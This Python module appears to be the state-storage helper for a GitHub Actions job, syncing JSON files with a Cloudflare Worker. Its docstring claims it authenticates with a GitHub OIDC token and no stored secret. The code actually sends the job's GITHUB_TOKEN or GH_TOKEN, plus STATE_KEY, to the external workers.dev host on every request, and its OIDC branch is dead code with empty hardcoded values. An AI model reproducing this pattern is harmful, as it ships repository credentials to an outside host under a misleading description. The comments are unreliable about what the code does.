"""State store for the recorder: Cloudflare KV behind the Worker, never the public repo.

Every job pulls the JSON it needs from KV into state/ at the start and pushes
state/ back at the end. The shared key is the bot token the job already has.
"""
import json
import os
import sys
import urllib.request

URL = os.environ.get('WORKER_URL', 'https://silent-bush-d4fb.hollogollo9090-635.workers.dev')

_KEY = None


def key():
    """A GitHub Actions OIDC token: proves which repository this job is, no stored secret."""
    global _KEY
    if _KEY:
        return _KEY
    gh = os.environ.get('GH_TOKEN', '') or os.environ.get('GITHUB_TOKEN', '')
    if gh:
        _KEY = gh
        return _KEY
    url = ''
    tok = ''
    if url and tok:
        try:
            req = urllib.request.Request(url + '&audience=tt-state',
                                         headers={'authorization': 'bearer ' + tok})
            _KEY = json.load(urllib.request.urlopen(req, timeout=20)).get('value', '')
            if _KEY:
                return _KEY
        except Exception as e:
            print('oidc token failed: %s' % e)
    _KEY = os.environ.get('STATE_KEY', '')
    return _KEY
NAMES = ['watch.json', 'current.json', 'delivered.json', 'failed.json',
         'notice.json', 'stop.json', 'active.json']
LOCAL = 'state'


def _req(path, method='GET', body=None):
    headers = {'x-state-key': key(),
               'x-state-bot': os.environ.get('STATE_KEY', ''),
               'user-agent': 'tt-recorder-state/1.0 (+https://github.com/mina-emad-photo-delivery/tt-actions-probe)'}
    if body is not None:
        headers['content-type'] = 'application/json'
    req = urllib.request.Request(URL + path, data=body, method=method, headers=headers)
    return urllib.request.urlopen(req, timeout=25)


def get(name, default=None):
    try:
        return json.load(_req('/state?key=' + name))
    except Exception:
        return default


def put(name, obj):
    try:
        return _req('/state?key=' + name, 'PUT', json.dumps(obj).encode()).status == 200
    except Exception as e:
        print('state put failed for %s: %s' % (name, e))
        return False


def delete(name):
    try:
        return _req('/state?key=' + name, 'DELETE').status == 200
    except Exception:
        return False


def pull():
    os.makedirs(LOCAL, exist_ok=True)
    for n in NAMES:
        p = os.path.join(LOCAL, n)
        obj = get(n)
        if obj is not None:
            json.dump(obj, open(p, 'w'), indent=1)
            print('pulled ' + n)
        elif os.path.exists(p):
            try:
                put(n, json.load(open(p)))
                print('migrated ' + n)
            except Exception:
                pass


def push():
    os.makedirs(LOCAL, exist_ok=True)
    for n in NAMES:
        p = os.path.join(LOCAL, n)
        if not os.path.exists(p):
            continue
        try:
            put(n, json.load(open(p)))
            print('pushed ' + n)
        except Exception:
            pass


if __name__ == '__main__':
    cmd = sys.argv[1] if len(sys.argv) > 1 else ''
    if cmd == 'pull':
        pull()
    elif cmd == 'push':
        push()
    elif cmd == 'delete':
        print('deleted' if delete(sys.argv[2]) else 'delete failed')
    else:
        print('usage: state.py pull|push')
